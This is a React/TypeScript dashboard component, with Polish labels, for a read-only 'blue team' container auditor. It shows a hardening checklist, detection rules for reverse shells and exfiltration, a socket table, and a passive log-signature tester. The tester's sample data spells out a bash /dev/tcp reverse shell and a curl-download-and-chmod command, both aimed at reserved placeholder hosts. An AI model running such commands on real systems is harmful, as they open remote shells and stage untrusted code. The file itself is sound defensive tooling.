import React, { useState } from 'react';
import {
  AlertTriangle,
  CheckCircle2,
  FlaskConical,
  Network,
  RefreshCw,
  Shield,
  ShieldAlert,
  Terminal,
} from 'lucide-react';
import type { AuditReport, RulesPayload } from '../types';

interface AuditorPanelProps {
  audit: AuditReport | null;
  rules: RulesPayload | null;
  isLoading: boolean;
  onRefreshAudit: () => void;
}

interface AnalysisResult {
  timestamp: string;
  mode: string;
  matched_count: number;
  verdict: 'ALERT' | 'CLEAN';
  matches: Array<{
    category: string;
    rule_id: string;
    name: string;
    severity: string;
    mitre: string;
    owasp: string;
    remediation: string;
  }>;
}

const SYNTHETIC_SAMPLES = [
  {
    label: 'Test detekcji Reverse Shell (log)',
    text: 'WARN proc=bash -i >& /dev/tcp/198.51.100.10/4444 0>&1 [syntetyczny log testowy RFC-5737]',
  },
  {
    label: 'Test detekcji ARTEX Drop /tmp (log)',
    text: 'WARN cmd=curl -o /tmp/agent.bin https://example.invalid/a && chmod +x /tmp/agent.bin [log testowy]',
  },
  {
    label: 'Test czystego zdarzenia',
    text: 'INFO python3 /opt/zia-trade/backend/auditor_server.py --healthcheck-ok',
  },
];

export const AuditorPanel: React.FC<AuditorPanelProps> = ({
  audit,
  rules,
  isLoading,
  onRefreshAudit,
}) => {
  const [sampleInput, setSampleInput] = useState(SYNTHETIC_SAMPLES[0].text);
  const [analysis, setAnalysis] = useState<AnalysisResult | null>(null);
  const [analyzing, setAnalyzing] = useState(false);

  const runTextCheck = async (textToCheck: string) => {
    setAnalyzing(true);
    try {
      const resp = await fetch('/api/audit/analyze-text', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ text: textToCheck }),
      });
      if (resp.ok) {
        const data = (await resp.json()) as AnalysisResult;
        setAnalysis(data);
      }
    } finally {
      setAnalyzing(false);
    }
  };

  return (
    <div className="flex flex-col gap-4">
      {/* Nagłówek i przycisk skanu */}
      <div className="glass-panel flex flex-wrap items-center justify-between gap-3 rounded-2xl p-4">
        <div className="flex items-center gap-3">
          <div className="flex h-10 w-10 items-center justify-center rounded-xl border border-emerald-500/30 bg-emerald-500/10">
            <Shield className="h-5 w-5 text-emerald-400" />
          </div>
          <div>
            <h2 className="text-base font-bold text-white">
              Wewnętrzny Audytor Kontenera (Reverse Shell & ARTEX Guard)
            </h2>
            <p className="text-xs text-slate-400">
              Dane na żywo z backendu <code className="text-cyan-300">/api/audit/run</code> · Tryb wyłącznie odczytowy (Blue Team)
            </p>
          </div>
        </div>

        <button
          onClick={onRefreshAudit}
          disabled={isLoading}
          className="flex items-center gap-2 rounded-xl border border-cyan-500/40 bg-cyan-500/15 px-4 py-2 text-xs font-semibold text-cyan-200 transition hover:bg-cyan-500/25 disabled:opacity-50"
        >
          <RefreshCw className={`h-4 w-4 ${isLoading ? 'animate-spin' : ''}`} />
          {isLoading ? 'Skanowanie...' : 'Uruchom live audyt'}
        </button>
      </div>

      {/* Wyniki kontroli hardeningu */}
      <div className="grid grid-cols-1 gap-4 xl:grid-cols-12">
        <section className="glass-panel rounded-2xl p-4 xl:col-span-7">
          <div className="mb-3 flex items-center justify-between">
            <h3 className="text-sm font-semibold text-white">Checklist Hardeningu Środowiska</h3>
            <span className="rounded-full border border-emerald-500/30 bg-emerald-500/10 px-2.5 py-0.5 font-mono text-xs text-emerald-300">
              Wynik: {audit?.hardening_score ?? 0}% ({audit?.checks_passed ?? 0}/{audit?.checks_total ?? 8})
            </span>
          </div>

          <div className="space-y-2.5">
            {(audit?.checks ?? []).map((chk) => (
              <div
                key={chk.id}
                className={`rounded-xl border p-3 ${
                  chk.passed
                    ? 'border-emerald-500/20 bg-emerald-500/5'
                    : 'border-amber-500/30 bg-amber-500/5'
                }`}
              >
                <div className="flex items-start justify-between gap-2">
                  <div className="flex items-center gap-2">
                    {chk.passed ? (
                      <CheckCircle2 className="h-4 w-4 shrink-0 text-emerald-400" />
                    ) : (
                      <AlertTriangle className="h-4 w-4 shrink-0 text-amber-400" />
                    )}
                    <div>
                      <span className="font-mono text-[11px] text-slate-400">{chk.id}</span>{' '}
                      <span className="text-xs font-semibold text-white">{chk.name}</span>
                    </div>
                  </div>
                  <span className="font-mono text-[11px] text-slate-300">{chk.detail}</span>
                </div>
                {!chk.passed && (
                  <p className="mt-1.5 pl-6 text-[11px] text-amber-200/90">
                    Zalecenie: {chk.recommendation}
                  </p>
                )}
              </div>
            ))}
          </div>
        </section>

        {/* Bezpieczny tester sygnatur logów */}
        <section className="glass-panel flex flex-col gap-3 rounded-2xl p-4 xl:col-span-5">
          <div className="flex items-center gap-2">
            <FlaskConical className="h-4 w-4 text-cyan-400" />
            <h3 className="text-sm font-semibold text-white">Bezpieczny Test Sygnatur (In-Memory)</h3>
          </div>
          <p className="text-xs text-slate-400">
            Wklej dowolną linię logu — analizator sprawdzi ją pasywnie regexem w pamięci (bez uruchamiania żadnego polecenia ani sieci).
          </p>

          <div className="flex flex-wrap gap-1.5">
            {SYNTHETIC_SAMPLES.map((s) => (
              <button
                key={s.label}
                onClick={() => {
                  setSampleInput(s.text);
                  void runTextCheck(s.text);
                }}
                className="rounded-lg border border-slate-700 bg-slate-900 px-2.5 py-1 text-[11px] text-slate-300 hover:border-cyan-400/50 hover:text-cyan-200"
              >
                {s.label}
              </button>
            ))}
          </div>

          <textarea
            value={sampleInput}
            onChange={(e) => setSampleInput(e.target.value)}
            rows={3}
            className="w-full rounded-xl border border-slate-700 bg-slate-950/80 p-2.5 font-mono text-xs text-slate-200 focus:border-cyan-400 focus:outline-none"
          />

          <button
            onClick={() => void runTextCheck(sampleInput)}
            disabled={analyzing}
            className="flex items-center justify-center gap-2 rounded-xl bg-cyan-500/20 px-4 py-2 text-xs font-semibold text-cyan-200 ring-1 ring-cyan-400/40 transition hover:bg-cyan-500/30 disabled:opacity-50"
          >
            <Terminal className="h-4 w-4" />
            {analyzing ? 'Analizowanie...' : 'Sprawdź linię logu przeciwko regułom'}
          </button>

          {analysis && (
            <div
              className={`rounded-xl border p-3 text-xs ${
                analysis.verdict === 'ALERT'
                  ? 'border-rose-500/40 bg-rose-500/10'
                  : 'border-emerald-500/35 bg-emerald-500/10'
              }`}
            >
              <div className="flex items-center justify-between font-semibold">
                <span className={analysis.verdict === 'ALERT' ? 'text-rose-300' : 'text-emerald-300'}>
                  Werdykt: {analysis.verdict} ({analysis.matched_count} dopasowań)
                </span>
                <span className="font-mono text-[10px] text-slate-400">{analysis.mode}</span>
              </div>
              {analysis.matches.length > 0 ? (
                <div className="mt-2 space-y-2">
                  {analysis.matches.map((m) => (
                    <div key={m.rule_id} className="rounded-lg border border-rose-500/25 bg-slate-950/70 p-2.5">
                      <div className="flex flex-wrap items-center gap-1.5 font-semibold text-rose-200">
                        <ShieldAlert className="h-3.5 w-3.5" />
                        <span>{m.rule_id}</span>
                        <span>·</span>
                        <span>{m.name}</span>
                      </div>
                      <p className="mt-1 text-[11px] text-slate-400">
                        Kategoria: {m.category} · MITRE: {m.mitre} · {m.owasp}
                      </p>
                      <p className="mt-1 text-[11px] text-emerald-300">Obrona: {m.remediation}</p>
                    </div>
                  ))}
                </div>
              ) : (
                <p className="mt-1 text-[11px] text-emerald-200">
                  Nie wykryto wskaźników Reverse Shell ani ARTEX/Eksfiltracji.
                </p>
              )}
            </div>
          )}

          {/* Higiena zmiennych środowiskowych */}
          <div className="mt-auto rounded-xl border border-slate-800 bg-slate-900/60 p-3 text-xs">
            <p className="font-semibold text-white">Higiena zmiennych środowiskowych</p>
            <p className="mt-1 text-slate-400">
              Łącznie zmiennych: <strong className="text-slate-200">{audit?.env_hygiene.total_vars ?? 0}</strong> ·
              Nazwy potencjalnie wrażliwe:{' '}
              <strong className="text-amber-300">
                {audit?.env_hygiene.sensitive_key_names_count ?? 0}
              </strong>
            </p>
            <p className="mt-1 text-[10px] text-slate-500">{audit?.env_hygiene.note}</p>
          </div>
        </section>
      </div>

      {/* Katalog sygnatur Reverse Shell i ARTEX */}
      <div className="grid grid-cols-1 gap-4 lg:grid-cols-2">
        <section className="glass-panel rounded-2xl p-4">
          <h3 className="mb-3 text-sm font-semibold text-rose-300">
            Reguły Detekcji: Reverse Shell (RS-001..005)
          </h3>
          <div className="space-y-2">
            {(rules?.reverse_shell_indicators ?? []).map((r) => (
              <div key={r.id} className="rounded-xl border border-slate-800 bg-slate-950/60 p-3 text-xs">
                <div className="flex items-center justify-between gap-2">
                  <span className="font-semibold text-white">
                    <span className="mr-1.5 font-mono text-rose-400">{r.id}</span>
                    {r.name}
                  </span>
                  <span className="font-mono text-[10px] text-amber-300">{r.mitre}</span>
                </div>
                <p className="mt-1 text-[11px] text-slate-400">{r.remediation}</p>
              </div>
            ))}
          </div>
        </section>

        <section className="glass-panel rounded-2xl p-4">
          <h3 className="mb-3 text-sm font-semibold text-amber-300">
            Reguły Detekcji: ARTEX / Eksfiltracja / Ucieczka (AX-001..005)
          </h3>
          <div className="space-y-2">
            {(rules?.artex_exfil_indicators ?? []).map((r) => (
              <div key={r.id} className="rounded-xl border border-slate-800 bg-slate-950/60 p-3 text-xs">
                <div className="flex items-center justify-between gap-2">
                  <span className="font-semibold text-white">
                    <span className="mr-1.5 font-mono text-amber-400">{r.id}</span>
                    {r.name}
                  </span>
                  <span className="font-mono text-[10px] text-cyan-300">{r.mitre}</span>
                </div>
                <p className="mt-1 text-[11px] text-slate-400">{r.remediation}</p>
              </div>
            ))}
          </div>
        </section>
      </div>

      {/* Live tabela gniazd TCP */}
      <section className="glass-panel rounded-2xl p-4">
        <div className="mb-3 flex items-center justify-between">
          <div className="flex items-center gap-2">
            <Network className="h-4 w-4 text-cyan-400" />
            <h3 className="text-sm font-semibold text-white">
              Aktywne Gniazda Sieciowe (/proc/net/tcp)
            </h3>
          </div>
          <span className="text-xs text-slate-400">
            Razem: {audit?.sockets_total ?? 0} · Połączenia zewnętrzne (ESTABLISHED):{' '}
            <strong className="text-cyan-300">{audit?.external_peers_count ?? 0}</strong>
          </span>
        </div>

        <div className="max-h-56 overflow-y-auto">
          <table className="w-full text-left text-xs">
            <thead className="sticky top-0 bg-slate-950/90 text-[11px] uppercase text-slate-400">
              <tr>
                <th className="py-1.5 pr-3">Proto</th>
                <th className="py-1.5 pr-3">Lokalny</th>
                <th className="py-1.5 pr-3">Zdalny</th>
                <th className="py-1.5 pr-3">Stan</th>
                <th className="py-1.5">Klasyfikacja</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-slate-800/70 font-mono text-[11px]">
              {(audit?.sockets ?? []).map((s, idx) => (
                <tr key={idx}>
                  <td className="py-1.5 pr-3 text-slate-400">{s.proto}</td>
                  <td className="py-1.5 pr-3 text-slate-200">{s.local}</td>
                  <td className="py-1.5 pr-3 text-slate-300">{s.remote}</td>
                  <td className="py-1.5 pr-3 text-cyan-300">{s.state}</td>
                  <td className="py-1.5">
                    {s.external_peer ? (
                      <span className="text-amber-300">ZEWNĘTRZNY (zweryfikuj)</span>
                    ) : (
                      <span className="text-emerald-400">LOKALNY / NASŁUCH</span>
                    )}
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </section>
    </div>
  );
};
